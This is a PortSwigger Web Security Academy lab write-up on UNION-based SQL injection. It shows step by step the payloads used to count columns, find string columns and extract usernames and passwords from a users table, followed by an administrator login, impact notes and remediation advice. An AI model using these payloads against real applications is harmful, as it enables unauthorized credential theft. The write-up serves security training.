# SQL Injection — UNION Attack: Retrieving Data from Other Tables

## 1. Lab Information

- **Platform:** PortSwigger Web Security Academy
- **Category:** SQL Injection
- **Lab:** SQL injection UNION attack, retrieving data from other tables
- **Difficulty:** Practitioner
- **Status:** Completed

**Lab URL:** https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables

## 2. Overview

This lab demonstrates how a UNION-based SQL injection vulnerability can be exploited to retrieve data from another database table.

The objective was to identify the number of columns returned by the original query, determine which columns accept string values, and retrieve usernames and passwords from the `users` table.

## 3. Objective

- Identify the SQL injection vulnerability.
- Determine the number of columns in the original query.
- Identify columns that accept string data.
- Retrieve usernames and passwords from the `users` table.
- Use the administrator credentials to authenticate successfully.

## 4. Scope

Testing was performed exclusively against the intentionally vulnerable PortSwigger Web Security Academy lab environment.

## 5. Tools Used

- Burp Suite Community Edition
- Burp Proxy
- Burp Repeater
- Web Browser

## 6. Methodology

### 6.1 Initial Request and SQL Injection Verification

I intercepted the product category request using Burp Suite and sent it to Repeater.

First, I appended a single quote (`'`) to the input parameter. The application returned an HTTP 500 Internal Server Error.

Next, I tested a SQL comment sequence (`'--`). The application returned HTTP 200 OK.

These responses provided initial indications that the input was affecting SQL query processing.

### 6.2 Determining the Number of Columns

I used UNION SELECT statements with different numbers of NULL values to determine the number of columns returned by the original query.

**Test 1 — One column**

```sql
' UNION SELECT NULL--
```

Result: HTTP 500 Internal Server Error.

**Test 2 — Two columns**

```sql
' UNION SELECT NULL, NULL--
```

Result: HTTP 200 OK.

The successful two-column UNION query indicated that the original query returned two columns.

### 6.3 Identifying Text-Compatible Columns

Next, I tested whether both columns could accept string values.

**Test 1 — String in the first column**

```sql
' UNION SELECT 'a', NULL--
```

Result: HTTP 200 OK.

**Test 2 — Strings in both columns**

```sql
' UNION SELECT 'a', 'a'--
```

Result: HTTP 200 OK.

Both tests were successful, indicating that both columns accepted string values.

### 6.4 Retrieving Usernames and Passwords

According to the lab description, the database contained a `users` table with username and password fields.

I used the following UNION-based SQL injection payload to retrieve the credentials:

```sql
' UNION SELECT username, password FROM users--
```

The application returned HTTP 200 OK.

The rendered response displayed the retrieved usernames and their corresponding passwords, including the administrator account.

### 6.5 Administrator Authentication

After retrieving the credentials, I opened the application's login page and entered the administrator username and corresponding password.

The login was successful, and the PortSwigger congratulations message confirmed that the lab had been completed.

## 7. Findings

| Finding | Result |
|---|---|
| Vulnerability | SQL Injection |
| Attack technique | UNION-based SQL Injection |
| Number of columns | 2 |
| First column | Accepts string data |
| Second column | Accepts string data |
| Database table | `users` |
| Retrieved information | Usernames and passwords |
| Authentication | Administrator login successful |
| Lab status | Completed |

## 8. Evidence

The following screenshots document the complete testing and exploitation process.

### 8.1 Initial Request

**Screenshot 0 — Initial intercepted request**

![Initial intercepted request](evidence/0.png)

### 8.2 SQL Injection Verification

**Screenshot 1 — Single quote test resulting in HTTP 500**

![Single quote test](evidence/1.png)

**Screenshot 2 — SQL comment test resulting in HTTP 200**

![SQL comment test](evidence/2.png)

### 8.3 Determining the Number of Columns

**Screenshot 3 — UNION SELECT with one NULL value resulting in HTTP 500**

![One NULL column test](evidence/3.png)

**Screenshot 4 — UNION SELECT with two NULL values resulting in HTTP 200**

![Two NULL columns test](evidence/4.png)

### 8.4 Identifying Text-Compatible Columns

**Screenshot 5 — Testing a string in the first column**

![First column string test](evidence/5.png)

**Screenshot 6 — Testing strings in both columns**

![Both columns string test](evidence/6.png)

### 8.5 Retrieving Database Credentials

**Screenshot 7 — UNION-based extraction of usernames and passwords**

![Credential extraction request](evidence/7.png)

**Screenshot 8 — Retrieved usernames and passwords in the rendered response**

![Retrieved credentials](evidence/8.png)

### 8.6 Administrator Authentication

**Screenshot 9 — Administrator credentials submitted through the login page**

![Administrator login](evidence/9.png)

**Screenshot 10 — Successful administrator login and lab completion**

![PortSwigger lab completion](evidence/10.png)

## 9. Impact

In a real-world application, a UNION-based SQL injection vulnerability could allow an attacker to retrieve sensitive information from database tables beyond those intended by the application.

Depending on database permissions and application configuration, exposed information may include usernames, password hashes, personal information, or other confidential records.

If credentials are exposed, an attacker may also be able to gain unauthorized access to user or administrator accounts.

## 10. Remediation

- Use parameterized queries and prepared statements.
- Avoid dynamically constructing SQL queries using untrusted user input.
- Apply appropriate input validation.
- Restrict database account privileges using the principle of least privilege.
- Store passwords using secure, salted password hashing algorithms.
- Handle database errors securely without exposing internal details.

## 11. References

- [PortSwigger — SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger — UNION Attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- [PortSwigger — Retrieving Data from Other Tables Lab](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables)

## 12. Key Learnings

- Identifying potential SQL injection vulnerabilities through input manipulation.
- Determining the number of columns using UNION SELECT.
- Identifying columns that accept string values.
- Retrieving information from other database tables.
- Understanding the impact of exposed database credentials.
- Demonstrating the risk through administrator authentication.

**Disclaimer:** This testing was performed in PortSwigger Web Security Academy's authorized lab environment for educational purposes.
